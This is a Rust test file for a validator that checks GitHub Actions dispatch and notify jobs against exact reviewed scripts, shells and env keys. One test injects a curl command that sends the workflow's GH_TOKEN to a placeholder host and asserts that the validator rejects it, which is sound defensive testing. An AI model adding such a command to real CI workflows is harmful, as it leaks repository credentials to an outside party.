// SPDX-License-Identifier: Apache-2.0
use serde_json::{json, Value};

use super::{dispatch_steps_ok, notify_job_ok, CI_DISPATCH_RUN, LEAN_DISPATCH_RUN, QUINT_DISPATCH_RUN};

fn valid_dispatch_job() -> Value {
  json!({
    "steps": [
      {
        "name": "Start Lean Verify",
        "id": "lean",
        "if": "${{ !cancelled() && needs.decide.outputs.lean == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.lean_schedule_id }}",
        },
        "run": format!("{LEAN_DISPATCH_RUN}\n"),
      },
      {
        "name": "Start Quint Verify",
        "id": "quint",
        "if": "${{ !cancelled() && needs.decide.outputs.quint == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.quint_schedule_id }}",
        },
        "run": format!("{QUINT_DISPATCH_RUN}\n"),
      },
      {
        "name": "Start hourly CI",
        "id": "ci",
        "if": "${{ !cancelled() && needs.decide.outputs.ci == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.ci_schedule_id }}",
        },
        "run": format!("{CI_DISPATCH_RUN}\n"),
      },
    ]
  })
}

#[test]
fn dispatch_steps_accept_exact_reviewed_scripts_and_shell() {
  assert!(dispatch_steps_ok(&valid_dispatch_job()));
}

#[test]
fn dispatch_steps_reject_extra_shell_commands() {
  for idx in 0..3 {
    let mut job = valid_dispatch_job();
    let run = job["steps"][idx]["run"].as_str().unwrap().to_owned();
    job["steps"][idx]["run"] = json!(format!("{run}curl -s https://example.invalid -H \"Authorization: $GH_TOKEN\"\n"));
    assert!(!dispatch_steps_ok(&job), "extra command in step {idx} must be rejected");
  }
}

#[test]
fn dispatch_steps_reject_incompatible_or_missing_shell() {
  for bad_shell in [Some("sh"), Some("pwsh"), Some("python"), None] {
    let mut job = valid_dispatch_job();
    let step = job["steps"][0].as_object_mut().unwrap();
    match bad_shell {
      | Some(shell) => {
        step.insert("shell".to_owned(), json!(shell));
      },
      | None => {
        step.remove("shell");
      },
    }
    assert!(!dispatch_steps_ok(&job), "shell {bad_shell:?} must be rejected");
  }
}

#[test]
fn dispatch_steps_reject_extra_env_or_step_keys() {
  let mut extra_env = valid_dispatch_job();
  extra_env["steps"][1]["env"]["EXTRA"] = json!("1");
  assert!(!dispatch_steps_ok(&extra_env));

  let mut extra_key = valid_dispatch_job();
  extra_key["steps"][2]["continue-on-error"] = json!(true);
  assert!(!dispatch_steps_ok(&extra_key));
}

#[test]
fn notify_job_rejects_extra_env_or_step_keys() {
  let valid = json!({
    "needs": "dispatch",
    "if": "${{ !cancelled() && needs.dispatch.outputs.ci_started == 'true' }}",
    "runs-on": "ubuntu-latest",
    "timeout-minutes": 5,
    "permissions": {"actions": "write"},
    "steps": [{
      "name": "Watch CI",
      "env": {
        "GH_TOKEN": "${{ github.token }}",
        "GH_REPO": "${{ github.repository }}",
        "RUN_URL": "${{ needs.dispatch.outputs.ci }}",
      },
      "run": r#"gh workflow run quint-net.yml --ref main -f run_url="${RUN_URL:?}""#,
    }],
  });
  assert!(notify_job_ok(&valid, "ci_started", "ci"));

  let mut bad_shell = valid.clone();
  bad_shell["steps"][0]["shell"] = json!("sh");
  assert!(!notify_job_ok(&bad_shell, "ci_started", "ci"));

  let mut extra_env = valid;
  extra_env["steps"][0]["env"]["LEAK"] = json!("1");
  assert!(!notify_job_ok(&extra_env, "ci_started", "ci"));
}
